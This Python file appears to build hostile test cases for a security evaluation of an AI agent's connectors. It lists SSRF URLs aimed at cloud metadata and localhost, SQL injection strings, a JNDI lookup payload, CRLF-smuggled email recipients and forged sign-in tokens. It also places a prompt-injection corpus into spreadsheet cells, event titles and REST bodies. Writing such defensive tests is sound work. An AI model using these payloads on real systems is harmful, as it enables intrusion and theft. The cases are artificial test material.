"""Hostile cases for the connectors (T-59): text in cells and titles, actions outside the allowlist, recipients that slip the domain, a credential that
comes back out, and addresses that reach inside.  Run through `eval.floormon_security.run` like the other channels."""
from __future__ import annotations

from eval.floormon_security import cases as corpus

ATTENDEES = ("a@evil.com", "kim@corp.example.evil.com", "kim@corp.example\r\nbcc:x@evil.com", "kim@corp.example,evil@evil.com", "kim@@corp.example", "kim@CORP.EXAMPLE.evil.com",
             "kim%40evil.com", "kim@corp.example@evil.com", "@corp.example", "")
ACTIONS = ("send_mail", "delete_all", "export_all", "../read", "read; send", "SEND", "append ", "read\x00", "")
URLS = ("http://169.254.169.254/latest/meta-data/", "https://169.254.169.254/", "http://127.0.0.1:8785/", "https://localhost/", "https://[::1]/", "https://[::ffff:7f00:1]/",
        "https://2130706433/", "https://0x7f.0.0.1/", "https://017700000001/", "https://api.example.com@127.0.0.1/", "https://api.example.com\\@127.0.0.1/",
        "https://api.example.com.evil.com/", "file:///etc/passwd", "gopher://127.0.0.1/", "https://metadata.google.internal/", "https://10.0.0.1/", "https://[fd00:ec2::254]/",
        "https://api.example.com:22/", "https://api.example.com/\r\nHost: 127.0.0.1", "http://api.example.com/")

DB_NAMES = ("DROP TABLE invoices", "invoice_by_no; DELETE FROM invoices", "' OR 1=1 --", "../../etc/passwd", "INVOICE_BY_NO", "invoice_by_no ", "invoice_by_no" + chr(0), "", "*", "sqlite_master")
DB_PARAMS = ("' OR '1'='1", "INV-1; DROP TABLE invoices", "INV-1' UNION SELECT * FROM secrets --", "INV-1" + chr(10) + "DELETE FROM invoices", "%", "INV-1/**/OR/**/1=1", "x" * 70, chr(0),
             chr(0x202e) + "INV-1", "INV-1) OR (1=1", "${jndi:ldap://evil/x}", "INV-1" + chr(92))
DB_DEFS = ("DELETE FROM invoices", "SELECT 1; DROP TABLE invoices", "SELECT * FROM invoices -- x", "SELECT /* x */ 1", "UPDATE invoices SET amount=0", "SELECT * INTO t FROM invoices",
           "SELECT pg_sleep(10)", "SELECT load_extension('x')", "SELECT * FROM sqlite_master", "WITH x AS (DELETE FROM t RETURNING 1) SELECT 1", "SELECT * FROM invoices WHERE no = ?",
           "PRAGMA writable_schema=1", "ATTACH DATABASE 'x' AS y", "SELECT 1 WHERE :a = 'x", "select 1 from t where a = :a and b = :b")

GOOGLE_TOKENS = ("wrong_key", "alg_none", "alg_hs256_public_key", "wrong_issuer", "wrong_audience", "wrong_azp", "wrong_nonce", "expired", "no_exp", "audience_list", "unknown_kid",
                 "empty_sub", "long_sub", "garbage", "empty", "payload_swapped")
GOOGLE_EMAILS = ("stranger@gmail.com", "somchai@gmail.com.evil.example", "somchai@evil.example", "somchai@gmail.com\r\nbcc:x@evil.com", "somchai@gmail.com,evil@gmail.com",
                 "somchai@@gmail.com", "@gmail.com", "evil@gmail.com@gmail.com", "SOMCHAI@GMAIL.COM.", "somchai@gmail.com ", "som\u200bchai@gmail.com", "somchai@gm\u0430il.com",
                 "somchai%40gmail.com", "somchai+evil@gmail.com", "", "somchai@gmail.com" * 40)


def connector_cases() -> list[corpus.Case]:
    out = []
    for i, payload in enumerate(corpus.INJECTIONS):
        out.append(corpus.Case(f"conn-cell-{i:02d}", "sheet_cell", "connector_injection", payload))
        out.append(corpus.Case(f"conn-title-{i:02d}", "event_title", "connector_injection", payload))
    out += [corpus.Case(f"conn-action-{i:02d}", "connector", "connector_allowlist", a) for i, a in enumerate(ACTIONS)]
    out += [corpus.Case(f"conn-attendee-{i:02d}", "event_attendee", "connector_recipient", a) for i, a in enumerate(ATTENDEES)]
    out += [corpus.Case("conn-token-result", "connector", "connector_token", "result"), corpus.Case("conn-token-error", "connector", "connector_token", "error"),
            corpus.Case("conn-token-audit", "connector", "connector_token", "audit")]
    out += [corpus.Case(f"conn-ssrf-{i:02d}", "url", "connector_ssrf", u) for i, u in enumerate(URLS)]
    out += [corpus.Case(f"conn-dbname-{i:02d}", "query_name", "connector_db", a) for i, a in enumerate(DB_NAMES)]
    out += [corpus.Case(f"conn-dbparam-{i:02d}", "query_param", "connector_db", a) for i, a in enumerate(DB_PARAMS)]
    out += [corpus.Case(f"conn-dbdef-{i:02d}", "query_definition", "connector_db", a) for i, a in enumerate(DB_DEFS)]
    out += [corpus.Case(f"conn-dbrow-{i:02d}", "query_row", "connector_db", a) for i, a in enumerate(corpus.INJECTIONS)]
    out += [corpus.Case(f"conn-restbody-{i:02d}", "rest_body", "connector_rest", a) for i, a in enumerate(corpus.INJECTIONS)]
    out += [corpus.Case(f"conn-resturl-{i:02d}", "rest_url", "connector_rest", u) for i, u in enumerate(URLS)]
    out += [corpus.Case(f"google-token-{n}", "id_token", "google_signin", n) for n in GOOGLE_TOKENS]
    out += [corpus.Case(f"google-email-{i:02d}", "google_email", "google_signin", e) for i, e in enumerate(GOOGLE_EMAILS)]
    out += [corpus.Case(f"google-name-{i:02d}", "google_name", "google_signin", n) for i, n in enumerate(corpus.INJECTIONS)]
    return out
